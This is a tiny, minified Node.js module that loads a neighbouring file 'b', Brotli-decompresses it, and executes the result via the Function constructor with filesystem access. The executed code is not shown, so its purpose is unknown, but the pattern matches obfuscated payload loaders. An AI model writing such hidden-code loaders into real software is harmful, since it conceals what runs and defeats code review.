import q9 from'node:fs'
import{brotliDecompressSync as z9}from'node:zlib'
let u9=new URL('b',import.meta.url)
let s9=''+z9(q9.readFileSync(u9))
Function('f',s9)(q9)